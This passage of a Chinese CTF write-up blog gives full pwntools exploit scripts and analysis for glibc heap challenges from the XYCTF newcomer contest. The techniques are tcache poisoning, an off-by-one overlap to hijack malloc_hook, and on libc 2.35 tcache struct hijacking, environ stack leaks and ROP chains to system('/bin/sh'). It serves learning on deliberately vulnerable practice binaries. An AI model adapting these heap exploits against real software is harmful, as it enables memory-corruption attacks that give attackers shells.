
def edit(idx, content=b'/bin/sh\x00'):
    r.recvuntil(b'>>> ')
    r.sendline(b'4')
    r.recvuntil(b'please input chunk_idx: ')
    r.sendline(str(idx).encode())
    r.sendline(content)

for i in range(7):
    add(i, 0x90)
add(7, 0x98)  # 可以利用off by one覆盖到下一个chunk的size字段
add(8, 0xf0)
add(9, 0x90)
add(10, 0x90)
add(11, 0x90)
for i in range(6, -1, -1):  # tcache 0xa0
    delete(i)

payload = b'\x00'*0x98+p8(0xa1)  # 实际上chunk8的size是0x1a0
edit(7, payload)
for i in range(12, 12+7):
    add(i, 0x190)
for i in range(12, 12+7):  # tcache 0x1a0
    delete(i)

delete(8)  # unsortedbin
add(19, 0xf0)  # 实际size是0x100，会从chunk8，也就是unsortedbin中被切割出来。然后chunk9就会有main arena的地址。之所以要这么做是因为chunk9没被free，而chunk8没法泄露地址。
# dbg()
view(9)  # chunk9 依然inused,也可以泄露19，但是偏移不太一样
libc_base = u64(r.recv(6)[-6:].ljust(8, b'\x00')) - 0x1ECBE0  # 可以通过vmmap确定
log.success('libc_base: ' + hex(libc_base))
malloc_hook = libc_base+0x1ecb70
one = [0xe3afe, 0xe3b01, 0xe3b04]

for i in range(0, 7):
    add(i, 0x90)  # 取完tcache 0xa0
# dbg()
add(20, 0x90)  # 取unsortedbin
delete(0)  # tcache
delete(9)  # tcache,其实就是chunk20
payload = p64(malloc_hook)
edit(20, payload)
add(21, 0x90)  # 取tcache 原本的chunk9，也是chunk20
add(22, 0x90)  # tcache 但是由于chunk9/20的fd被修改，申请到了malloc-0x33的位置
payload = p64(libc_base+one[1])
edit(22, payload)
add(23, 0x90)  # 触发hook

r.interactive()
```

### 0x0E ptmalloc2 it’s myheap

##### 分析

有add，delete和view三个函数，还有一个泄露puts地址的函数。add函数会申请一个0x18的chunk作为data chunk记录用户申请的buf chunk的size、inused和buf chunk的地址，并且把data chunk记录在chunk list当中，限制只能申请15个chunk。delete和view函数会检查inused字段。delete函数会先释放data chunk后释放buf chunk，然后置零inused，但是并不会将其他信息清零。libc版本是2.35，版本比较高，不能通过hook来getshell，但是可以通过IO_file等手法来攻击。这里选择通过堆风水来申请到栈上构建ROP来getshell。

可以注意到，data chunk是比较好控制的。data chunk上储存着堆地址，如果我想要泄露这个地址，只需要在释放过一个chunk后，再申请一个0x18的chunk就能泄露这些信息。并且也能修改inused字段，这也就意味着我们有机会double free。当然tcache在高版本下没那么好double free，但是可以修改完inused之后利用uaf实现一个chunk同时进入fastbin和tcachebin中，接着就是修改fd到栈上即可，这个fd需要与0x20对齐，并进行key加密。这是一种思路。

还有另一种思路，可以通过修改data chunk上的buf地址，修改为堆头的地址，然后修改`tcache_perthread_struct`，劫持tcachebin链表，将栈地址写到特定偏移上，然后再申请相应大小的chunk就能申请到栈上。下面的exp利用的是这种思路。

关于栈地址的泄露，由于出题人送了libc地址，所以可以利用environ来获取栈地址，再通过调试找到合适的偏移写入rop链即可。但是实际上栈地址增长不规律，所以exp有1/16几率打通。

##### EXP

```python
from pwn import *
r = process('./vuln')
# r = remote('xyctf.top', 28743)
libc = ELF('./libc.so.6')  # 2.35
e = ELF('./vuln')
context.log_level = 'debug'

def dbg(script=''):
    gdb.attach(r, script)
    pause()

def add(idx, size, content=b'/bin/sh\x00'):
    r.recvuntil(b'>>> ')
    r.sendline(b'1')
    r.recvuntil(b'please input chunk_idx: ')
    r.sendline(str(idx).encode())
    r.recvuntil(b'Enter chunk size: ')
    r.sendline(str(size).encode())
    r.recvuntil(b'Enter chunk data: ')
    r.send(content)

def view(idx):
    r.recvuntil(b'>>> ')
    r.sendline(b'3')
    r.recvuntil(b'Enter chunk id: ')
    r.sendline(str(idx).encode())

def delete(idx):
    r.recvuntil(b'>>> ')
    r.sendline(b'2')
    r.recvuntil(b'Enter chunk id: ')
    r.sendline(str(idx).encode())

def gift():
    r.recvuntil(b'>>> ')
    r.sendline(b'114514')
    r.recvuntil(b'0x')
    puts_addr = int(r.recv(12), 16)
    libc_base = puts_addr-libc.symbols['puts']
    return libc_base

libc_base = gift()
log.success('libc_base: '+hex(libc_base))
environ_addr = libc_base+libc.symbols['__environ']
system_addr = libc_base+libc.sym['system']
binsh_addr = libc_base+next(libc.search(b'/bin/sh\x00'))
rdi_addr = libc_base+0x2a3e5
ret = 0x401750

add(0, 0x18)
delete(0)
add(1, 0x18, b'a'*0x10)
view(1)
r.recvuntil(b'a'*0x10)
heap_base = u64(r.recv(6).ljust(8, b'\x00'))-0x2c0
log.success('heap_base: '+hex(heap_base))
delete(1)

add(0, 0x20)  # 0x30
add(1, 0x20)  # 0x30
add(2, 0x50)  # 0x60,用来分隔开top chunk
delete(1)
delete(0)

base = heap_base & 0xffff
base = base+0x10
add(3, 0x18, p64(0x1)*2+p64(heap_base+0x10))  # 0x20
delete(1)  # 相当于堆头给释放了。这里是通过修改堆头内容来改变tcache链表，使得下一次获取chunk可以打到目标位置。
payload = b'\x00\x00\x01'
payload = payload.ljust(0x88, b'\x00')
payload += p64(environ_addr)
# dbg('b *add_chunk \n b *delete_chunk \n b *view_chunk')
add(1, 0x280, payload)  # x0290
add(4, 0x20, b'\x20')  # 0x30
view(4)
stack = u64(r.recvuntil('\x7f')[-6:].ljust(8, b'\x00'))
log.success('stack: '+hex(stack))

rbp = stack-(0xe20-0xd30)  # 栈位置不固定，有概率打通。原意是劫持add函数的ret地址
delete(1)
payload = b'\x00\x00\x00\x00\x01'
payload = payload.ljust(0x90, b'\x00')
payload += p64(rbp)
add(1, 0x280, payload)
log.success('rsp: '+hex(rbp))

dbg('b* add_chunk+303')
add(5, 0x30, p64(0xdeadbeef)+p64(rdi_addr) +
    p64(binsh_addr)+p64(ret)+p64(system_addr))

r.interactive()
```

##### 调试

![myheap打通失败的栈](./images/05.webp)

![myheap打通成功的栈](./images/06.webp)

### 0x0F ptmalloc2 it’s myheap pro

##### 分析

这题和上一题的差别在于：限制了size最大不能超过fastbin大小，然后也没直接给出libc地址。所以这道题需要考虑三个问题：泄露堆地址，泄露libc地址，泄露栈地址。泄露堆地址很简单，依然是利用data chunk申请0x18大小就能泄露。但是libc地址，则至少需要一个大于tcachebin_max的chunk才能被放到unsortedbin中。栈地址则劫持data chunk后利用environ来泄露。所以主要的难点其实在于libc的泄露。

想要释放一个大于0x410的chunk，我们得想办法修改datachunk的size字段和相应buf chunk的size字段。我们考虑伪造一个可以造成chunk重叠的fake chunk，并且劫持一个data chunk使它于fake chunk相关联，如此一来我们就可以重新申请到fake chunk，并且修改其内容，从而改掉与其重叠的chunk的size大于0x410，释放掉我们就得到了unsortedbin中的chunk，通过打印fake chunk我们就能泄露libc地址。

泄露栈地址如出一辙，但是只需要劫持data chunk打到environ即可，然后找到add_chunk函数的ret地址偏移，后续我们把rop链写到其上即可。但是关于打栈就需要思考一下了。因为这题限制了size最大只能0x80，所以不能用上一题的劫持Tcachebin堆头的思路。这里我们依然利用fake chunk来伪造一个data chunk，使得其可以控制另一个fake chunk2，这样我们就可以通过fake chunk2被释放后申请来修改其相邻被释放chunk的fd，从而申请到栈上。

##### EXP

```python
from pwn import *
r = process('./vuln')
# r = remote('xyctf.top', 28743)
libc = ELF('./libc.so.6')  # 2.35
e = ELF('./vuln')
context.log_level = 'debug'

def dbg(script=''):
    gdb.attach(r, script)
    pause()

def cmd(cho):
    r.sendlineafter(b'>>> ', str(cho).encode())

def add(i, size, content=b'/bin/sh\x00'):
    cmd(1)
    r.sendlineafter(b'[?] please input chunk_idx: ', str(i).encode())
    r.sendlineafter(b'[?] Enter chunk size: ', str(size).encode())
    r.sendafter(b'[?] Enter chunk data: ', content)

def show(idx):
    cmd(3)
    r.sendlineafter(b'[?] Enter chunk id: ', str(idx).encode())

def delete(idx):
    cmd(2)
    r.sendlineafter(b"[?] Enter chunk id: ", str(idx).encode())

def exit():
    cmd(4)

def de_heap(this, new_next):
    base = 0
    new_next = new_next ^ this
    base = this << 12

def en_heap(this, old_next):
    result = 0
    this = this >> 12
    result = this ^ old_next
    return result

# dbg('b *delete_chunk \n b *add_chunk \n b *view_chunk')

add(0, 0x20)
add(1, 0x20)
add(2, 0x50)
delete(1)
delete(0)
# 0->1
# 取的是tcache 0x20中原本chunk 1的data_chunk做chunk 3的buf_chunk，所以可以泄露chunk 1的地址
add(3, 0x18, p64(0x31)*2)
show(3)
r.recvuntil(p64(0x31)*2)
heap_base = u64(r.recv(6)[-6:].ljust(8, b'\x00'))-0x310

print("heap_base=", hex(heap_base))
delete(3)  # 注意此时tcache 0x20反向了，因为是先释放的datachunk再释放bufchunk的

add(0, 0x20)
add(1, 0x20)
# heapbase+0x420，伪造了个fake chunk，但实际上空出来的位置距离top chunk的size字段只有0x18的空间。这里布置堆风水，后续利用这个堆重叠几乎可以达到任何地方。
pay = b'a'*0x40+p64(0)+p64(0x91)
add(3, 0x60, pay)
add(4, 0x60)

add(5, 0x60)#一个就会占地0x90
add(5, 0x60)
add(5, 0x60)
add(5, 0x60)
add(5, 0x60)
add(5, 0x60)
add(5, 0x60)
add(5, 0x60)
add(5, 0x60)
add(5, 0x60)

add(7, 0x50, (p64(0)+p64(0x81))*5)  # fake chunk2
add(8, 0x50)
add(10, 0x50)
add(5, 0x60)

delete(1)
delete(0)
target = heap_base+0x420
base = target & 0xffff
base = base+0x10
# chunk 3的buf chunk是chunk 1的data chunk，位置在0x2a0。顺便把chunk 1的INUSED改了，所以可以实现double free
add(3, 0x18, p64(0x1)*2+p16(base))  # p64也行

delete(1)  # free到了tcache 0x90，与下方两个chunk重叠

# 取的是tcache 0x90，然后把下方重叠的chunk 4的data chunk和buf chunk的size字段给改了，伪造了个0x500的chunk，这样绕过了程序的size检查，可以释放到unsortedbin中，泄露libc地址。前面申请了一堆chunk就是为了这个做准备的。
add(6, 0x80, p64(0)*3+p64(0x21)+p64(0x500) +
    p64(1)+p64(heap_base+0x470)+p64(0x511))
delete(4)  # unsortedbin 0x510
show(6)  # 打印main_arena的地址
r.recvuntil(p64(0x511))
libc_base = u64(r.recv(6)[-6:].ljust(8, b'\x00'))-0x21ace0  # 通过vmmap调试可以得到这个偏移
print("libc_base=", hex(libc_base))
environ = 0x00222200+libc_base
one = [0x50a47, 0xebc81, 0xebc85, 0xebc88]
for i in range(0, 4):
    one[i] = one[i]+libc_base

delete(6)  # tcache 0x90
pay = p64(0)*3+p64(0x21)+p64(0x50)+p64(1)+p64(environ)
add(6, 0x80, pay)  # 获取栈地址
show(4)
stack = u64(r.recvuntil('\x7f')[-6:].ljust(8, b'\x00'))
print("stack_addr=", hex(stack))
ret = stack-(0x62208-0x620c8)  # 找到add_chunk函数返回的时候的ret地址
rbp = ret-0x8

delete(6)  # tcache 0x90
pay = p64(0)*3+p64(0x21)+p64(0x50)+p64(1)+p64(heap_base+0xad0)

add(6, 0x80, pay)
delete(10)  # tcache 0x60必须要先释放chunk10，不然后面劫持chunk8的fd，链表中没有chunk用来打栈。高版本会检查chunk链表数量
delete(8)  # tcache 0x60
delete(4)  # tcache 0x80
print("heap_base=", hex(heap_base))
# 2.35下的fd加密。这里选rbp地址而非直接ret地址是因为fd有对齐要求。
next1 = en_heap(heap_base+0xb20, rbp)
add(4, 0x70, p64(0)*5+p64(0x21)+p64(0x50)+p64(1) +
    # 这里将chunk8的inused改为1了。0xb20就是chunk8的buf chunk地址。chunk8此时是free的状态，所以修改fd就可以打栈了。
    p64(heap_base+0xb20)+p64(0x61)+p64(next1))

add(9, 0x50, b'a')  # 取tcache 0x60，也就是原本的chunk8
delete(4)  # 这里释放多一个是因为tcache 0x20中没有有效chunk了，所以补一下
# gdb.attach(p,"b *0x4014be")
print("ret:", hex(ret))
pop_rdx_rbx = 0x11f2e7+libc_base
system = libc_base + 0x050d70
bin_sh = libc_base+0x1d8678
pop_rdi = libc_base+0x2a3e5
ret_addr = 0x4014BF
add(11, 0x50, p64(rbp)+p64(pop_rdi)+p64(bin_sh) +
    p64(ret_addr)+p64(system))  # 写rop，结束战斗。注意栈平衡问题。

r.interactive()
```

### 0x10

新生赛：让新生感到后悔的比赛。说实话还是能学到很多东西的。出得很好，下次别出了（bushi

堆题还是很不熟悉，都是靠xswlhhh椰撑起来的，是时候努力刷一刷buu的题了。

本博客采用 [知识共享署名-非商业性使用-相同方式共享 4.0
国际许可协议(CC BY-NC-SA 4.0) 发布.](https://creativecommons.org/licenses/by-nc-sa/4.0/deed.zh)
因本人技术水平和知识面有限, 内容如有纰漏或者需要修正的地方, 欢迎大家指正。转载请注明来自[C_LBY's blog](https://c-lby.github.io)！
